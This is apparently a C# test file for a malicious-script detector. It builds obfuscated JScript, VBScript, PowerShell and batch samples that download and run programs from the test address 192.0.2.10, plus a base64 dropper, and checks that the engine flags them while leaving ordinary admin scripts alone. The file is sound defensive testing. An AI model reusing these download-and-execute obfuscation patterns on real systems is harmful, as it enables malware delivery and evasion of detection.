using System.Diagnostics;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Scripts;
using Rempart.Core.Models;

namespace Rempart.Service.Cli;

/// <summary>
/// Cerveau « scripts » : imitations INOFFENSIVES de scripts camouflés (adresses réservées aux tests 192.0.2.x, jamais
/// exécutées, analysées en mémoire) et scripts sains ordinaires. Les mots sensibles sont découpés (S) pour que ce programme
/// ne contienne aucun motif d'attaque complet.
/// </summary>
internal static class ScriptBrainTests
{
    private static string S(params string[] parts) => string.Concat(parts);

    private static byte[] Text(string s) => Encoding.UTF8.GetBytes(s);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        var o = new ScanOptions
        {
            MaliciousThreshold = options.MaliciousThreshold,
            SuspiciousThreshold = options.SuspiciousThreshold,
            UseCache = false
        };

        ScanResult Scan(string script, string name) => engine.ScanBuffer(Text(script), name, o);

        void Caught(string label, string script, string name)
        {
            var r = Scan(script, name);
            var brain = r.Findings.FirstOrDefault(f => f.RuleId == ScriptBrain.RuleId);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Verdict == Verdict.Malicious && brain is not null,
                "neutralisé dès l'arrivée, avec explication");
        }

        void Calm(string label, string script, string name)
        {
            var r = Scan(script, name);
            truth($"Cerveau scripts : {label} ({r.Score})", r.Verdict != Verdict.Malicious && r.Findings.All(f => f.RuleId != ScriptBrain.RuleId),
                "aucun avis du cerveau (faux positif évité)");
        }

        string url = "http://192.0.2.10/";

        // 1. JScript : objet et méthode découpés, commande en codes de caractères.
        string js = "var a = \"WS\" + \"cr\" + \"ipt\" + \".\" + \"Sh\" + \"ell\";\n" +
                    "var o = new this[\"Acti\" + \"veX\" + \"Object\"](a);\n" +
                    "var c = String.fromCharCode(112,111,119,101,114,115,104,101,108,108) + \" -w hidden -c \\\"iwr " + url + "a.txt -OutFile $env:TEMP\\\\a.txt\\\"\";\n" +
                    "o[\"Ru\" + \"n\"](c, 0, false);\n";
        Caught("JScript qui cache son objet et sa commande", js, "facture.js");

        // 2. VBScript : code entier écrit en Chr() accumulés, puis Execute.
        string hiddenVbs = S("Create", "Object(\"WScr", "ipt.She", "ll\").R", "un \"cmd /c cu", "rl -o %TE", "MP%\\x.exe ", url, "x.exe\", 0");
        var vbs = new StringBuilder("Dim s\r\n");
        foreach (char ch in hiddenVbs)
        {
            vbs.Append("s = s & Chr(").Append((int)ch).Append(")\r\n");
        }

        vbs.Append("Exe").Append("cute s\r\n");
        Caught("VBScript écrit en codes de caractères", vbs.ToString(), "commande.vbs");

        // 3. PowerShell : commande encodée en Base64 (UTF-16).
        string inner = S("I", "EX (New-Obj", "ect Net.Web", "Client).Down", "loadString('", url, "p.ps1')");
        string ps = "$e = '" + Convert.ToBase64String(Encoding.Unicode.GetBytes(inner)) + "'\r\n" +
                    S("power", "shell") + " -NoProfile -WindowStyle Hidden -EncodedCommand $e\r\n";
        Caught("PowerShell à commande encodée", ps, "mise-a-jour.ps1");

        // 4. PowerShell : codes de caractères puis exécution dynamique.
        string payload = S("iwr ", url, "q.ps1 -UseBasicParsing | i", "ex");
        string codes = string.Join(",", payload.Select(ch => ((int)ch).ToString(System.Globalization.CultureInfo.InvariantCulture)));
        Caught("PowerShell en codes de caractères", "$c = -join ((" + codes + ") | % {[char]$_})\r\n& ([scriptblock]::Create($c))\r\n", "outil.ps1");

        // 5. Batch : commande reconstituée par fragments de variables et bruit.
        var bat = new StringBuilder("@echo off\r\nset a=po\r\nset b=wer\r\nset c=shell\r\n");
        bat.Append("%a%%b%%c% -w h").Append("idden -c \"iwr ").Append(url).Append("b.exe -OutFile %TEMP%\\b.exe; start %TEMP%\\b.exe\"\r\n");
        for (int i = 0; i < 8; i++)
        {
            bat.Append("c%qz").Append(i).Append("%u%xw").Append(i).Append("%rl -o %TEMP%\\f").Append(i).Append(".txt ").Append(url).Append("f.txt\r\n");
        }

        Caught("Batch à fragments de variables", bat.ToString(), "installer.cmd");

        // 6. JScript qui transporte un programme encodé (faux programme minimal, inerte).
        var program = new byte[512];
        program[0] = (byte)'M';
        program[1] = (byte)'Z';
        BitConverter.GetBytes(0x80).CopyTo(program, 0x3C);
        program[0x80] = (byte)'P';
        program[0x81] = (byte)'E';
        string dropper = "var d = \"" + Convert.ToBase64String(program) + "\";\n" +
                         S("var x = new Active", "XObject(\"MSXML2.DOM", "Document\").createElement(\"b\"); x.dataType = \"bin.", "base64\"; x.text = d;\n") +
                         S("var s = new Active", "XObject(\"ADODB.Str", "eam\"); s.Type = 1; s.Open(); s.Write(x.nodeTyped", "Value); s.Save", "ToFile(\"C:\\\\Users\\\\Public\\\\u.exe\", 2);\n");
        Caught("JScript qui transporte un programme", dropper, "document.js");

        // 7. Script gonflé (2 Mo de lignes inutiles) avec la commande cachée au milieu : dépliage borné dans le temps.
        var big = new StringBuilder();
        for (int i = 0; i < 26_000; i++)
        {
            big.Append("var q").Append(i).Append(" = \"").Append((i * 7919 % 100_000).ToString("D5", System.Globalization.CultureInfo.InvariantCulture))
                .Append("kxqzvbnmlpoiuytrewq\"; // ").Append(i % 13 == 0 ? "remplissage sans aucun sens\n" : "\n");
            if (i == 13_000)
            {
                big.Append(js);
            }
        }

        var sw = Stopwatch.StartNew();
        var padded = Scan(big.ToString(), "LPO-2026-0042.js");
        truth($"Cerveau scripts : script gonflé de 2 Mo ({padded.Score}, {sw.Elapsed.TotalSeconds:F1} s)",
            padded.Verdict == Verdict.Malicious && sw.Elapsed < TimeSpan.FromSeconds(20), "neutralisé, sans y passer des minutes");

        // Dépliage : chaque procédé reconnu.
        var reversed = ScriptBrain.Examine("Dim t\r\nt = StrReverse(\"" + new string(S("cmd /c ", "whoami").Reverse().ToArray()) + "\")\r\n", ".vbs");
        truth("Déplieur : texte inversé (VBScript)", reversed.Unfold.Techniques.Contains(ScriptUnfolder.TReverse) &&
                                                     reversed.Unfold.Commands.Any(c => c.Contains("whoami", StringComparison.Ordinal)), "commande retrouvée");
        var markers = ScriptBrain.Examine("var u = \"h#t#t#p#:#/#/#1#9#2#.#0#.#2#.#1#0#/#z#.#e#x#e#\".split(\"#\").join(\"\");\n", ".js");
        truth("Déplieur : caractères parasites retirés (JScript)", markers.Unfold.Techniques.Contains(ScriptUnfolder.TMarkers) &&
                                                                     markers.Unfold.Normalized.Contains(url + "z.exe", StringComparison.Ordinal), "adresse retrouvée");
        var format = ScriptBrain.Examine("$n = \"{2}{0}{1}\" -f 'ke-Exp','ression','Invo'\r\n", ".ps1");
        truth("Déplieur : texte réordonné (PowerShell -f)", format.Unfold.Normalized.Contains(S("Invoke-", "Expression"), StringComparison.Ordinal),
            "nom de commande retrouvé");
        var replaced = ScriptBrain.Examine("$a = 'NeXXXw-ObjXXXect' -replace 'XXX',''\r\n", ".ps1");
        truth("Déplieur : -replace (PowerShell)", replaced.Unfold.Normalized.Contains("New-Object", StringComparison.Ordinal), "texte rétabli");

        // Scripts sains ordinaires : aucun avis.
        Calm("VBScript d'administration ordinaire",
            "Option Explicit\r\nDim sh, fso, msg\r\nSet sh = CreateObject(\"WScript.Shell\")\r\nSet fso = CreateObject(\"Scripting.FileSystemObject\")\r\n" +
            "msg = \"Bonjour \" & sh.ExpandEnvironmentStrings(\"%USERNAME%\") & \", sauvegarde terminée.\"\r\n" +
            "Set re = New RegExp\r\nre.Pattern = \"\\d+\"\r\nSet m = re.Execute(msg)\r\nsh.Run \"notepad.exe C:\\rapport.txt\", 1, False\r\nWScript.Echo msg\r\n",
            "sauvegarde.vbs");
        Calm("bibliothèque JavaScript (Node)",
            "'use strict';\nconst path = require('path');\nmodule.exports = function (s) { return eval('(' + s + ')'); };\n" +
            "var b = \"" + Convert.ToBase64String(new byte[3000]) + "\";\n", "utils.js");
        var bundle = new StringBuilder("\"use strict\";\n");
        for (int i = 0; i < 60; i++)
        {
            bundle.Append("/***/ ").Append(i).Append(": ((module, exports, __webpack_require__) => { const m").Append(i)
                .Append(" = __webpack_require__(").Append(i + 100).Append("); module.exports = { run: (a) => \"wmic \" + \"process \" + a }; }),\n");
        }

        bundle.Append("const isPowerShell = shellPath.endsWith('pwsh.exe');\nconst vbs = 'Set sh = CreateObject(\"WScript.Shell\")';\n");
        Calm("extension d'éditeur (bundle Node qui cite WSH)", bundle.ToString(), "main.js");
        Calm("script Batch de compilation",
            "@echo off\r\nsetlocal\r\nset OUT=%~dp0build\r\nif not exist \"%OUT%\" mkdir \"%OUT%\"\r\necho Compilation ^& tests ^> %OUT%\\log.txt\r\n" +
            "\"%JAVA_HOME%\\bin\\javac\" -d \"%OUT%\" src\\*.java\r\nif errorlevel 1 goto :erreur\r\necho OK\r\ngoto :eof\r\n:erreur\r\necho Echec\r\n",
            "build.cmd");
        Calm("installation PowerShell ordinaire",
            "$ErrorActionPreference = 'Stop'\r\n$dest = Join-Path $env:TEMP 'setup.msi'\r\nWrite-Host (\"Téléchargement vers {0}\" -f $dest)\r\n" +
            "Invoke-WebRequest -Uri 'https://example.com/setup.msi' -OutFile $dest\r\nStart-Process msiexec.exe -ArgumentList '/i', $dest, '/qb' -Wait\r\n",
            "installer.ps1");
        Calm("script WSH qui écrit un rapport HTML",
            "var fso = new ActiveXObject(\"Scripting.FileSystemObject\");\nvar f = fso.CreateTextFile(\"rapport.html\", true);\n" +
            "for (var i = 0; i < 10; i++) { f.WriteLine(\"<tr><td>\" + i + \"</td><td>\" + (i * i) + \"</td></tr>\"); }\nf.Close();\n" +
            "new ActiveXObject(\"WScript.Shell\").Run(\"rapport.html\");\n", "rapport.js");
    }
}
